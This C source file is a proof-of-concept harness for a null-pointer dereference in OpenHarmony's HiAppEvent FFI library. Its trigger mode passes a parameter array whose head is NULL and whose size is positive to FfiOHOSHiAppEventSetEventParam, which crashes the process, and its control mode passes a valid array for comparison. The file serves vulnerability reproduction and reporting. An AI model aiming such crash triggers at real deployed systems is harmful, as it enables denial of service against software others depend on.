/* Malformed-input client for the OpenHarmony CJ HiAppEvent FFI.
 *
 * Case: hiappevent-cj-params-null-head (CWE-476)
 * Source: base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp
 *         AddParams2EventPack() at :136 dereferences params.head in a
 *         `for (i = 0; i < params.size; i++)` loop with no null check, and
 *         both FFI entry points hand the caller's CArrParameters straight to
 *         it (FfiOHOSHiAppEventWrite :208, FfiOHOSHiAppEventSetEventParam :417).
 *
 * The FFI structs are defined in frameworks/cj/ffi/include/common.h:
 *     struct CParameters    { uint8_t valueType; char *key; void *value; int64_t size; };
 *     struct CArrParameters { CParameters *head; int64_t size; };
 *
 * Build note: hiappevent has no ninja target in this tree's x86_64_virt config,
 * so the library has to be produced before this client can be run. The client
 * is written against the exported C ABI and needs no headers from the tree.
 *
 *   cc -O1 -g -o poc_hiappevent poc.c -ldl
 *   ./poc_hiappevent <path-to-libhiappevent_cj_ffi.z.so> trigger
 *   ./poc_hiappevent <path-to-libhiappevent_cj_ffi.z.so> control
 *
 * Expected: trigger exits with SIGSEGV (139) on the first loop iteration;
 * control returns normally, which shows the crash is specific to the
 * null-head/positive-size combination rather than a general ABI mismatch.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    uint8_t valueType;
    char *key;
    void *value;
    int64_t size;
} CParameters;

typedef struct {
    CParameters *head;
    int64_t size;
} CArrParameters;

_Static_assert(sizeof(void *) == 8, "x86_64 caller required");
_Static_assert(sizeof(CArrParameters) == 16, "unexpected array ABI");

enum { INT32_VALUE = 1 };

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    const int trigger = !strcmp(argv[2], "trigger");

    /* RTLD_LAZY：这份重建库是按部分目标链接的，FFIData 等符号未解析；
     * RTLD_NOW 会在加载时立刻重定位并在 dlopen 内部崩溃，掩盖真正的目标。 */
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    int32_t (*set_event_param)(CArrParameters, char *, char *) =
        (int32_t (*)(CArrParameters, char *, char *))dlsym(lib, "FfiOHOSHiAppEventSetEventParam");
    if (!set_event_param) {
        fprintf(stderr, "missing FfiOHOSHiAppEventSetEventParam\n");
        return 4;
    }

    int32_t value = 42;
    CParameters one = {.valueType = INT32_VALUE, .key = (char *)"k", .value = &value, .size = 0};

    /* trigger: size claims one element, head is NULL -> head->valueType on a
     * null pointer inside AddParams2EventPack.
     * control: same call with a real element array, must not crash. */
    CArrParameters params;
    params.head = trigger ? NULL : &one;
    params.size = 1;

    printf("case=params_%s head=%p size=%lld\n", argv[2], (void *)params.head,
           (long long)params.size);
    fflush(stdout);

    int32_t ret = set_event_param(params, (char *)"domain", (char *)"name");
    printf("case=params_%s returned=%d\n", argv[2], ret);
    return 0;
}
